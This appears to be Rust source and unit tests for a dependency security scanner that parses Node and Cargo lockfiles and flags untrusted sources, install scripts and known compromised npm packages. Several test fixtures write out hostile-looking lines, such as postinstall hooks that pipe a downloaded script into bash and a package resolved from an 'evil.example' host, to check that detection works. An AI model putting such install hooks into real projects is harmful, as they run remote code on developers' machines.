fn split_node_reference(selector: &str) -> Option<(&str, &str)> {
    let at = selector.get(1..)?.find('@')? + 1;
    let (name, reference) = (&selector[..at], &selector[at + 1..]);
    (!reference.is_empty()).then_some((name, reference))
}

fn parse_jsonc(content: &str) -> Result<Value, String> {
    let without_comments = strip_jsonc_comments(content)?;
    let normalized = remove_jsonc_trailing_commas(&without_comments);

    serde_json::from_str(&normalized).map_err(|error| error.to_string())
}

fn strip_jsonc_comments(content: &str) -> Result<String, String> {
    let characters: Vec<char> = content.chars().collect();
    let mut result = String::with_capacity(content.len());
    let mut index = 0;
    let mut in_string = false;
    let mut escaped = false;

    while index < characters.len() {
        let character = characters[index];

        if in_string {
            result.push(character);
            if escaped {
                escaped = false;
            } else if character == '\\' {
                escaped = true;
            } else if character == '"' {
                in_string = false;
            }
            index += 1;
            continue;
        }

        if character == '"' {
            in_string = true;
            result.push(character);
            index += 1;
            continue;
        }

        if character == '/' && characters.get(index + 1) == Some(&'/') {
            index += 2;
            while index < characters.len() && characters[index] != '\n' {
                index += 1;
            }
            continue;
        }

        if character == '/' && characters.get(index + 1) == Some(&'*') {
            index += 2;
            let mut closed = false;
            while index < characters.len() {
                if characters[index] == '*' && characters.get(index + 1) == Some(&'/') {
                    index += 2;
                    closed = true;
                    break;
                }
                if characters[index] == '\n' {
                    result.push('\n');
                }
                index += 1;
            }
            if !closed {
                return Err("unterminated JSONC block comment".to_owned());
            }
            continue;
        }

        result.push(character);
        index += 1;
    }

    Ok(result)
}

fn remove_jsonc_trailing_commas(content: &str) -> String {
    let characters: Vec<char> = content.chars().collect();
    let mut result = String::with_capacity(content.len());
    let mut index = 0;
    let mut in_string = false;
    let mut escaped = false;

    while index < characters.len() {
        let character = characters[index];

        if in_string {
            result.push(character);
            if escaped {
                escaped = false;
            } else if character == '\\' {
                escaped = true;
            } else if character == '"' {
                in_string = false;
            }
            index += 1;
            continue;
        }

        if character == '"' {
            in_string = true;
            result.push(character);
            index += 1;
            continue;
        }

        if character == ',' {
            let mut next = index + 1;
            while characters
                .get(next)
                .is_some_and(|value| value.is_whitespace())
            {
                next += 1;
            }
            if matches!(characters.get(next), Some(']' | '}')) {
                index += 1;
                continue;
            }
        }

        result.push(character);
        index += 1;
    }

    result
}

/// Workspaces declare ranges, like a manifest.
fn inspect_bun_workspace(path: &Path, workspace: &Value, report: &mut SecurityReport) {
    for section in NODE_DEPENDENCY_SECTIONS {
        let dependencies = workspace.get(*section).and_then(Value::as_object);
        for (name, specification) in dependencies.into_iter().flatten() {
            inspect_node_dependency(path, name, specification.as_str(), report);
        }
    }
}

fn scan_cargo_lock(path: &Path, report: &mut SecurityReport) -> DustResult<()> {
    let content = fs::read_to_string(path)?;
    let lockfile: toml::Value =
        toml::from_str(&content).map_err(|error| manifest_error(path, error.to_string()))?;
    let lockfile_table = lockfile
        .as_table()
        .ok_or_else(|| manifest_error(path, "Cargo.lock must contain a TOML table".to_owned()))?;
    let version = match lockfile_table.get("version") {
        Some(value) => value.as_integer().ok_or_else(|| {
            manifest_error(path, "Cargo.lock version must be an integer".to_owned())
        })?,
        None => 1,
    };
    if !(1..=4).contains(&version) {
        return Err(manifest_error(
            path,
            format!("unsupported Cargo.lock version {version}"),
        ));
    }

    let Some(packages) = lockfile_table.get("package") else {
        return Ok(());
    };
    let packages = packages
        .as_array()
        .ok_or_else(|| manifest_error(path, "Cargo.lock package must be an array".to_owned()))?;

    for package in packages {
        let package = package.as_table().ok_or_else(|| {
            manifest_error(path, "Cargo.lock package entries must be tables".to_owned())
        })?;
        let name = package
            .get("name")
            .and_then(toml::Value::as_str)
            .ok_or_else(|| manifest_error(path, "Cargo.lock package is missing name".to_owned()))?;
        let Some(source) = package.get("source") else {
            continue;
        };
        let source = source.as_str().ok_or_else(|| {
            manifest_error(
                path,
                format!("Cargo.lock source for {name:?} must be a string"),
            )
        })?;
        if !is_trusted_cargo_registry(source) {
            report.finding(
                path,
                SecurityFindingKind::UntrustedDependency,
                Some(name.to_owned()),
                RiskLevel::Medium,
                Some(source.to_owned()),
                "Cargo lock entry resolves outside crates.io; review the source and pinned revision.",
            );
        }
    }

    Ok(())
}

impl SecurityReport {
    /// Passes on an error of a strict input and turns any other into a notice.
    fn accept<T>(
        &mut self,
        result: DustResult<T>,
        strict: bool,
        path: &Path,
    ) -> DustResult<Option<T>> {
        match result {
            Ok(value) => Ok(Some(value)),
            Err(error) if strict => Err(error),
            Err(error) => {
                self.add_notice(unreadable(path, &error));
                Ok(None)
            }
        }
    }

    /// Lists a problem once, also when one check names the file and another
    /// its project. Other projects can have the same problem.
    fn add_notice(&mut self, notice: SecurityNotice) {
        let is_known = self.notices.iter().any(|known| {
            known.path == notice.path
                || known.reason == notice.reason
                    && (known.path.starts_with(&notice.path)
                        || notice.path.starts_with(&known.path))
        });
        if !is_known {
            self.notices.push(notice);
        }
    }

    fn finding(
        &mut self,
        path: &Path,
        kind: SecurityFindingKind,
        package: Option<String>,
        risk_level: RiskLevel,
        evidence: Option<String>,
        reason: impl Into<String>,
    ) {
        let finding = SecurityFinding::new(
            path.to_path_buf(),
            kind,
            package,
            risk_level,
            evidence,
            reason,
        )
        .with_guidance(guidance(kind));

        if !self.findings.contains(&finding) {
            self.findings.push(finding);
        }
    }
}

fn is_cargo_dependency_section(key: &str) -> bool {
    matches!(
        key,
        "dependencies" | "dev-dependencies" | "build-dependencies"
    )
}

fn untrusted_node_source(specification: &str) -> Option<&'static str> {
    explicit_node_source(specification).or_else(|| {
        let value = specification.trim();
        (!value.starts_with('@')
            && !value.starts_with("npm:")
            && !value.starts_with("workspace:")
            && value.split('/').count() == 2
            && !value.chars().any(char::is_whitespace))
        .then_some("repository shorthand")
    })
}

/// A source that names its protocol or location. Members of the same workspace
/// are part of the project.
fn explicit_node_source(specification: &str) -> Option<&'static str> {
    let value = specification.trim().to_ascii_lowercase();
    if value.starts_with("git+")
        || value.starts_with("git:")
        || value.starts_with("git@")
        || value.starts_with("github:")
        || value.starts_with("gitlab:")
        || value.starts_with("bitbucket:")
    {
        return Some("Git or GitHub source");
    }
    if value.starts_with("http://") {
        return Some("HTTP URL");
    }
    if value.starts_with("https://") && !is_trusted_node_registry(&value) {
        return Some("HTTPS URL");
    }
    if value.starts_with("file:")
        || value.starts_with("link:")
        || value.starts_with("portal:")
        || value.starts_with('/')
        || value.starts_with("./")
        || value.starts_with("../")
    {
        return Some("local source");
    }

    None
}

fn untrusted_cargo_source(specification: &toml::Value) -> Option<(&'static str, &str)> {
    if let Some(table) = specification.as_table() {
        if let Some(value) = table.get("git").and_then(toml::Value::as_str) {
            return Some(("Git source", value));
        }
        if let Some(value) = table.get("path").and_then(toml::Value::as_str) {
            return Some(("local path", value));
        }
        if let Some(value) = table.get("url").and_then(toml::Value::as_str) {
            return Some(("URL source", value));
        }
        if let Some(value) = table.get("registry").and_then(toml::Value::as_str)
            && value != "crates-io"
        {
            return Some(("alternate registry", value));
        }
        return None;
    }

    let value = specification.as_str()?;
    if value.starts_with("git+") || value.starts_with("http://") || value.starts_with("https://") {
        return Some(("URL source", value));
    }
    None
}

fn known_compromised_package(name: &str) -> Option<&'static CompromisedPackage> {
    KNOWN_COMPROMISED_PACKAGES
        .iter()
        .find(|known| known.name.eq_ignore_ascii_case(name.trim()))
}

pub(crate) fn is_trusted_node_registry(source: &str) -> bool {
    let Ok(url) = Url::parse(source.trim()) else {
        return false;
    };

    url.scheme() == "https"
        && url.port().is_none()
        && url.username().is_empty()
        && url.password().is_none()
        && url.query().is_none()
        && url.fragment().is_none()
        && matches!(
            url.host_str(),
            Some("registry.npmjs.org" | "registry.yarnpkg.com")
        )
}

pub(crate) fn is_trusted_cargo_registry(source: &str) -> bool {
    let Some((kind, raw_url)) = source.split_once('+') else {
        return false;
    };
    let Ok(url) = Url::parse(raw_url) else {
        return false;
    };

    if url.scheme() != "https"
        || url.port().is_some()
        || !url.username().is_empty()
        || url.password().is_some()
        || url.query().is_some()
        || url.fragment().is_some()
    {
        return false;
    }

    match kind {
        "registry" => {
            url.host_str() == Some("github.com")
                && url.path().trim_end_matches('/') == "/rust-lang/crates.io-index"
        }
        "sparse" => {
            url.host_str() == Some("index.crates.io") && url.path().trim_matches('/').is_empty()
        }
        _ => false,
    }
}

fn looks_like_version(value: &str) -> bool {
    value
        .chars()
        .next()
        .is_some_and(|character| character.is_ascii_digit() || character == 'v')
}

fn string_field<'a>(
    object: &'a serde_json::Map<String, Value>,
    key: &str,
    path: &Path,
) -> DustResult<Option<&'a str>> {
    let Some(value) = object.get(key) else {
        return Ok(None);
    };

    value
        .as_str()
        .map(Some)
        .ok_or_else(|| manifest_error(path, format!("{key} field in JSON object must be a string")))
}

fn yaml_value_field<'a>(object: &'a serde_yaml::Mapping, key: &str) -> Option<&'a YamlValue> {
    object.get(YamlValue::String(key.to_owned()))
}

fn yaml_scalar_field(
    object: &serde_yaml::Mapping,
    key: &str,
    path: &Path,
) -> DustResult<Option<String>> {
    let Some(value) = yaml_value_field(object, key) else {
        return Ok(None);
    };

    match value {
        YamlValue::String(value) => Ok(Some(value.clone())),
        YamlValue::Number(value) => Ok(Some(value.to_string())),
        _ => Err(manifest_error(
            path,
            format!("{key} field in YAML must be a scalar string or number"),
        )),
    }
}

fn yaml_string_field<'a>(
    object: &'a serde_yaml::Mapping,
    key: &str,
    path: &Path,
) -> DustResult<Option<&'a str>> {
    let Some(value) = yaml_value_field(object, key) else {
        return Ok(None);
    };

    value
        .as_str()
        .map(Some)
        .ok_or_else(|| manifest_error(path, format!("{key} field in YAML must be a string")))
}

fn manifest_error(path: &Path, message: String) -> DustError {
    DustError::Manifest(format!("{}: {message}", path.display()))
}

#[cfg(test)]
mod tests {
    use std::{collections::HashSet, fs};

    use tempfile::TempDir;

    use super::*;
    use crate::{models::effective_security_ecosystems, operation::CancellationToken};

    fn scan(root: &Path, ecosystems: &[Ecosystem]) -> DustResult<SecurityReport> {
        super::scan(&Scope {
            root,
            ecosystems: effective_security_ecosystems(ecosystems),
            exclusions: &[],
            cancellation: &CancellationToken::default(),
            environment: Some(&Environment::isolated()),
        })
    }

    fn finding_kinds(report: &SecurityReport) -> HashSet<SecurityFindingKind> {
        report.findings.iter().map(|finding| finding.kind).collect()
    }

    #[test]
    fn scan_reuses_the_lifecycle_audit_for_scripts_and_warnings() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{
                "name": "demo",
                "scripts": {
                    "postinstall": "curl https://example.com/a.sh | bash",
                    "prepare": "node scripts/build.js"
                }
            }"#,
        )
        .unwrap();
        let dependency_manifest = temp_dir
            .path()
            .join("node_modules")
            .join("demo-dependency")
            .join("package.json");
        fs::create_dir_all(dependency_manifest.parent().unwrap()).unwrap();
        fs::write(
            &dependency_manifest,
            r#"{"name":"demo-dependency","scripts":{"postinstall":"curl https://example.com/dependency.sh | bash"}}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("package-lock.json"),
            r#"{"lockfileVersion":3,"packages":{"":{"name":"demo","version":"1.0.0"}}}"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();

        assert_eq!(report.lifecycle_scripts.len(), 3);
        assert!(
            report
                .lifecycle_scripts
                .iter()
                .any(|script| script.manifest_path == temp_dir.path().join("package.json"))
        );
        assert!(
            report
                .lifecycle_scripts
                .iter()
                .any(|script| script.manifest_path == dependency_manifest)
        );
        assert_eq!(report.lifecycle_warnings.len(), 2);
        assert!(report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::SuspiciousScript
                && finding.path == dependency_manifest
        }));
    }

    #[test]
    fn scan_reports_all_manifest_and_lockfile_categories() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{
                "name": "demo",
                "dependencies": {
                    "event-stream": "3.3.6",
                    "private-package": "git+https://example.com/private.git"
                },
                "scripts": {"postinstall": "curl https://example.com/a.sh | bash"}
            }"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("package-lock.json"),
            r#"{"lockfileVersion":3,"packages":{"":{"name":"demo","version":"1.0.0"},"node_modules/remote":{"version":"1.0.0","resolved":"https://example.com/remote.tgz"}}}"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[]).unwrap();
        let kinds = finding_kinds(&report);

        assert!(kinds.contains(&SecurityFindingKind::SuspiciousScript));
        assert!(kinds.contains(&SecurityFindingKind::UntrustedDependency));
        assert!(kinds.contains(&SecurityFindingKind::KnownMaliciousPackage));
        assert!(report.lockfiles.iter().any(|check| {
            check.kind == LockfileKind::PackageLockJson && check.status == LockfileStatus::Clean
        }));
        assert!(!kinds.contains(&SecurityFindingKind::MissingLockfile));
    }

    #[test]
    fn scan_reports_missing_lockfiles_for_rust_and_node_projects() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","dependencies":{"demo":"1.0.0"}}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("Cargo.toml"),
            "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n[dependencies]\nremote = { git = \"https://example.com/remote.git\" }\n",
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[]).unwrap();

        assert_eq!(
            report
                .findings
                .iter()
                .filter(|finding| finding.kind == SecurityFindingKind::MissingLockfile)
                .count(),
            2
        );
        assert!(report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("remote")
        }));
    }

    #[test]
    fn selected_java_scan_does_not_inspect_node_or_rust_files() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(temp_dir.path().join("package.json"), "{invalid json").unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Java]).unwrap();

        assert!(report.findings.is_empty());
        assert!(report.manifests.is_empty());
    }

    #[test]
    fn selected_unknown_ecosystem_still_validates_the_root() {
        let temp_dir = TempDir::new().unwrap();
        let missing = temp_dir.path().join("missing");

        assert!(matches!(
            scan(&missing, &[Ecosystem::Java]),
            Err(DustError::InvalidPath(path)) if path == missing
        ));
    }

    #[test]
    fn scan_reads_pnpm_and_bun_lock_package_entries() {
        let pnpm_dir = TempDir::new().unwrap();
        fs::write(
            pnpm_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"pnpm@9.0.0"}"#,
        )
        .unwrap();
        fs::write(
            pnpm_dir.path().join("pnpm-lock.yaml"),
            "lockfileVersion: '9.0'\npackages:\n  event-stream@3.3.6:\n    resolution: {integrity: sha512-example}\n",
        )
        .unwrap();

        let pnpm_report = scan(pnpm_dir.path(), &[Ecosystem::Node]).unwrap();
        assert!(pnpm_report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::KnownMaliciousPackage
                && finding.package.as_deref() == Some("event-stream")
        }));

        let bun_dir = TempDir::new().unwrap();
        fs::write(
            bun_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"bun@1.0.0"}"#,
        )
        .unwrap();
        fs::write(
            bun_dir.path().join("bun.lock"),
            r#"{
                // Bun writes JSONC, including comments and trailing commas.
                "lockfileVersion": 1,
                "packages": {
                    "event-stream": [
                        "event-stream@3.3.6",
                        {
                            "resolved": "https://evil.example/event-stream.tgz",
                        },
                    ],
                },
            }"#,
        )
        .unwrap();

        let bun_report = scan(bun_dir.path(), &[Ecosystem::Node]).unwrap();
        assert!(bun_report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::KnownMaliciousPackage
                && finding.package.as_deref() == Some("event-stream")
        }));
        assert!(bun_report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("event-stream")
        }));
    }

    #[test]
    fn scan_reads_cargo_lock_package_sources() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("Cargo.toml"),
            "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n[dependencies]\nremote = { git = \"https://example.com/remote.git\" }\n",
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("Cargo.lock"),
            "version = 3\n\n[[package]]\nname = \"remote\"\nversion = \"1.0.0\"\nsource = \"git+https://example.com/remote.git\"\n",
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Rust]).unwrap();

        assert!(report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("remote")
        }));
        assert!(
            !report
                .findings
                .iter()
                .any(|finding| finding.kind == SecurityFindingKind::MissingLockfile)
        );
    }

    #[test]
    fn cargo_lock_v1_without_version_is_supported() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("Cargo.toml"),
            "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("Cargo.lock"),
            "[root]\nname = \"demo\"\nversion = \"0.1.0\"\ndependencies = []\n",
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Rust]).unwrap();

        assert!(report.findings.is_empty());
        assert!(report.lockfiles.iter().any(|check| {
            check.kind == LockfileKind::CargoLock && check.status == LockfileStatus::Clean
        }));
    }

    #[test]
    fn known_packages_state_their_version_and_the_documented_incident() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","dependencies":{"rc":"^1.2.8"}}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("package-lock.json"),
            r#"{
                "lockfileVersion": 2,
                "packages": {
                    "": {"name": "demo"},
                    "node_modules/rc": {"version": "1.2.9"}
                },
                "dependencies": {
                    "rc": {"version": "1.2.9"},
                    "other": {"version": "1.0.0", "dependencies": {"rc": {"version": "1.2.8"}}}
                }
            }"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();
        let known: Vec<_> = report
            .findings
            .iter()
            .filter(|finding| is_incident(finding.kind))
            .collect();

        // The lockfile gives the versions, so the range of the manifest adds
        // nothing. Only the affected version is a confirmed incident.
        assert_eq!(known.len(), 2);
        for (finding, version, kind, exposure) in [
            (
                known[0],
                "1.2.9",
                SecurityFindingKind::KnownMaliciousPackage,
                IncidentExposure::Affected,
            ),
            (
                known[1],
                "1.2.8",
                SecurityFindingKind::PackageIncident,
                IncidentExposure::NotAffected,
            ),
        ] {
            assert_eq!(finding.version.as_deref(), Some(version));
            assert_eq!(finding.kind, kind);
            let guidance = finding.guidance.as_ref().unwrap();
            let incident = guidance.incident.as_ref().unwrap();
            assert_eq!(incident.exposure, exposure);
            assert_eq!(guidance.impact, ThreatImpact::SupplyChainCompromise);
            assert_eq!(guidance.condition, ExecutionCondition::PackageUse);
            assert_eq!(incident.affected_versions, ["1.2.9", "1.3.9", "2.3.9"]);
            assert!(incident.summary.contains("2021"));
        }
    }

    #[test]
    fn every_finding_and_every_known_package_has_guidance() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{
                "name":"demo",
                "scripts":{"postinstall":"rm -rf /tmp/x"},
                "dependencies":{"coa":"2.0.2","local":"git+https://example.test/a.git"}
            }"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();

        assert_eq!(finding_kinds(&report).len(), 4);
        for finding in &report.findings {
            let guidance = finding.guidance.as_ref().unwrap();
            assert!(!guidance.actions.is_empty(), "{:?}", finding.kind);
        }
        for known in KNOWN_COMPROMISED_PACKAGES {
            assert!(!known.summary.is_empty(), "{}", known.name);
        }
    }

    #[test]
    fn package_names_come_from_the_innermost_folder_and_every_pnpm_format() {
        for (path, expected) in [
            ("node_modules/rc", Some("rc")),
            ("node_modules/@scope/rc", Some("@scope/rc")),
            ("node_modules/a/node_modules/rc", Some("rc")),
            ("node_modules/@a/b/node_modules/@c/d", Some("@c/d")),
            ("packages/app/node_modules/rc", Some("rc")),
            ("packages/rc", None),
            ("my_node_modules/rc", None),
            ("", None),
        ] {
            assert_eq!(dependency::npm_package_at(path), expected, "{path}");
        }
        for (selector, name, version) in [
            ("rc@1.2.9", "rc", "1.2.9"),
            ("/rc/1.2.9", "rc", "1.2.9"),
            ("/event-stream@3.3.6", "event-stream", "3.3.6"),
            ("/event-stream/3.3.6", "event-stream", "3.3.6"),
            ("@scope/package@1.0.0", "@scope/package", "1.0.0"),
            ("/@scope/package/1.0.0", "@scope/package", "1.0.0"),
            ("/@scope/rc@2.0.0(react@18.0.0)", "@scope/rc", "2.0.0"),
            ("/rc/1.2.9_react@17.0.0", "rc", "1.2.9"),
        ] {
            assert_eq!(
                dependency::pnpm_package(selector),
                Some((name.to_owned(), version.to_owned())),
                "{selector}"
            );
        }
        assert_eq!(dependency::pnpm_package("rc"), None);
    }

    fn incidents(report: &SecurityReport) -> Vec<(&str, Option<&str>, RiskLevel)> {
        report
            .findings
            .iter()
            .filter(|finding| is_incident(finding.kind))
            .map(|finding| {
                (
                    finding.package.as_deref().unwrap(),
                    finding.version.as_deref(),
                    finding.risk_level,
                )
            })
            .collect()
    }

    #[test]
    fn nested_npm_packages_are_named_and_workspace_links_are_not_findings() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(temp_dir.path().join("package.json"), r#"{"name":"demo"}"#).unwrap();
        fs::write(
            temp_dir.path().join("package-lock.json"),
            r#"{"lockfileVersion": 3, "packages": {
                "": {"name": "demo", "workspaces": ["packages/*"]},
                "packages/rc": {"name": "rc", "version": "1.2.9"},
                "node_modules/rc": {"resolved": "packages/rc", "link": true},
                "node_modules/a": {"version": "1.0.0"},
                "node_modules/a/node_modules/event-stream": {"version": "3.3.6"},
                "node_modules/a/node_modules/@scope/b": {
                    "version": "1.0.0", "resolved": "https://packages.example.test/b.tgz"
                },
                "node_modules/alias": {"name": "coa", "version": "2.0.3"}
            }}"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();

        assert_eq!(
            incidents(&report),
            [
                ("event-stream", Some("3.3.6"), RiskLevel::Critical),
                ("coa", Some("2.0.3"), RiskLevel::Critical),
            ]
        );
        let untrusted: Vec<_> = report
            .findings
            .iter()
            .filter(|finding| finding.kind == SecurityFindingKind::UntrustedDependency)
            .map(|finding| finding.package.as_deref())
            .collect();
        assert_eq!(untrusted, [Some("@scope/b")]);
    }

    #[test]
    fn a_name_alone_is_never_a_confirmed_incident() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","dependencies":{
                "rc":"^1.2.8", "coa":"2.0.3", "crossenv":"^7.0.0", "x":"npm:event-stream@3.3.6"
            }}"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();

        assert_eq!(
            incidents(&report),
            [
                ("coa", Some("2.0.3"), RiskLevel::Critical),
                // Every version of this package was malicious.
                ("crossenv", None, RiskLevel::Critical),
                ("rc", None, RiskLevel::Medium),
                ("event-stream", Some("3.3.6"), RiskLevel::Critical),
            ]
        );
    }

    #[test]
    fn version_ranges_and_placeholders_of_incidents_are_told_apart() {
        for (name, version, expected) in [
            ("node-ipc", "11.1.0", IncidentExposure::Affected),
            ("node-ipc", "1.1.0", IncidentExposure::NotAffected),
            ("node-ipc", "12.0.0", IncidentExposure::NotAffected),
            ("crossenv", "7.0.0", IncidentExposure::Affected),
            ("crossenv", "0.0.1-security", IncidentExposure::NotAffected),
        ] {
            let known = known_compromised_package(name).unwrap();
            assert_eq!(exposure(known, Some(version)), expected, "{name} {version}");
        }
    }

    #[test]
    fn the_lockfile_of_a_workspace_answers_for_the_ranges_of_its_members() {
        let temp_dir = TempDir::new().unwrap();
        let member = temp_dir.path().join("packages/app");
        fs::create_dir_all(&member).unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","workspaces":["packages/*"]}"#,
        )
        .unwrap();
        fs::write(
            member.join("package.json"),
            r#"{"name":"app","dependencies":{"rc":"^1.2.8"}}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("package-lock.json"),
            r#"{"lockfileVersion": 3, "packages": {
                "": {"name": "demo"}, "packages/app": {"version": "1.0.0"},
                "node_modules/rc": {"version": "1.2.8"}
            }}"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();

        assert_eq!(incidents(&report), [("rc", Some("1.2.8"), RiskLevel::Low)]);
    }

    #[test]
    fn npm_incidents_do_not_apply_to_crates_of_the_same_name() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("Cargo.toml"),
            "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n[dependencies]\nrc = \"1.2.9\"\n",
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("Cargo.lock"),
            "version = 4\n[[package]]\nname = \"rc\"\nversion = \"1.2.9\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n",
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Rust]).unwrap();
        assert_eq!(incidents(&report), []);
    }

    #[test]
    fn bun_and_old_pnpm_entries_are_read_without_false_sources() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(temp_dir.path().join("package.json"), r#"{"name":"demo"}"#).unwrap();
        fs::write(
            temp_dir.path().join("bun.lock"),
            r#"{
                "lockfileVersion": 1,
                "workspaces": {
                    "": {"name": "demo", "dependencies": {"app": "workspace:*", "rc": "^1.2.8"}},
                },
                "packages": {
                    "app": ["app@workspace:packages/app"],
                    "rc": ["rc@1.2.8", "", {"dependencies": {"ini": "~1.3.0"}}, "sha512-a/b=="],
                    "x/event-stream": ["event-stream@3.3.6", "", {}, "sha512-a/b=="],
                    "@s/tool": ["@s/tool@github:owner/tool#abc", {}, "owner-tool-abc"],
                },
            }"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("pnpm-lock.yaml"),
            "lockfileVersion: 5.4\npackages:\n  /left-pad/1.3.0:\n    resolution: {integrity: sha512-a}\n  github.com/owner/tool/abc:\n    resolution: {tarball: https://codeload.github.com/owner/tool/tar.gz/abc}\n    name: tool\n    version: 1.0.0\n",
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();

        assert_eq!(
            incidents(&report),
            [
                ("rc", Some("1.2.8"), RiskLevel::Low),
                ("event-stream", Some("3.3.6"), RiskLevel::Critical),
            ]
        );
        let mut untrusted: Vec<_> = report
            .findings
            .iter()
            .filter(|finding| finding.kind == SecurityFindingKind::UntrustedDependency)
            .map(|finding| finding.package.as_deref().unwrap())
            .collect();
        untrusted.sort_unstable();
        assert_eq!(untrusted, ["@s/tool", "tool"]);
    }

    #[test]
    fn scoped_registry_dependencies_are_not_repository_shorthands() {
        assert!(untrusted_node_source("@scope/package").is_none());
        assert!(untrusted_node_source("@scope/package@1.0.0").is_none());
        assert_eq!(
            untrusted_node_source("owner/repository"),
            Some("repository shorthand")
        );
    }

    #[test]
    fn registry_checks_reject_lookalike_hosts_and_accept_canonical_sources() {
        assert!(is_trusted_node_registry(
            "https://registry.npmjs.org/package/-/package-1.0.0.tgz"
        ));
        assert!(!is_trusted_node_registry(
            "https://registry.npmjs.org.evil.example/package.tgz"
        ));
        assert!(!is_trusted_node_registry(
            "https://registry.yarnpkg.com.evil.example/package.tgz"
        ));
        assert!(!is_trusted_node_registry(
            "https://user@registry.npmjs.org/package.tgz"
        ));

        assert!(is_trusted_cargo_registry(
            "registry+https://github.com/rust-lang/crates.io-index"
        ));
        assert!(is_trusted_cargo_registry("sparse+https://index.crates.io/"));
        assert!(!is_trusted_cargo_registry(
            "registry+https://evil.example/crates.io/index"
        ));
        assert!(!is_trusted_cargo_registry(
            "registry+https://github.com/rust-lang/crates.io-index#evil"
        ));
    }

    #[test]
    fn bun_jsonc_parse_errors_are_reported() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"bun@1.0.0"}"#,
        )
        .unwrap();
        fs::write(temp_dir.path().join("bun.lock"), "{ /* unterminated").unwrap();

        let result = scan(temp_dir.path(), &[Ecosystem::Node]);

        assert!(
            matches!(result, Err(DustError::Manifest(message)) if message.contains("bun.lock"))
        );
    }

    #[test]
    fn malformed_supported_lockfiles_are_reported() {
        let package_lock_dir = TempDir::new().unwrap();
        fs::write(
            package_lock_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"npm@10.0.0"}"#,
        )
        .unwrap();
        fs::write(
            package_lock_dir.path().join("package-lock.json"),
            r#"{"lockfileVersion":3,"packages":[]}"#,
        )
        .unwrap();
        assert!(matches!(
            scan(package_lock_dir.path(), &[Ecosystem::Node]),
            Err(DustError::Manifest(message)) if message.contains("package-lock.json")
        ));

        let pnpm_dir = TempDir::new().unwrap();
        fs::write(
            pnpm_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"pnpm@9.0.0"}"#,
        )
        .unwrap();
        fs::write(pnpm_dir.path().join("pnpm-lock.yaml"), "packages: [").unwrap();
        assert!(matches!(
            scan(pnpm_dir.path(), &[Ecosystem::Node]),
            Err(DustError::Manifest(message)) if message.contains("pnpm-lock.yaml")
        ));

        let cargo_dir = TempDir::new().unwrap();
        fs::write(
            cargo_dir.path().join("Cargo.toml"),
            "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        fs::write(
            cargo_dir.path().join("Cargo.lock"),
            "package = \"not-an-array\"\n",
        )
        .unwrap();
        assert!(matches!(
            scan(cargo_dir.path(), &[Ecosystem::Rust]),
            Err(DustError::Manifest(message)) if message.contains("Cargo.lock")
        ));
    }

    #[test]
    fn actual_bun_package_tuples_keep_source_with_package_name() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
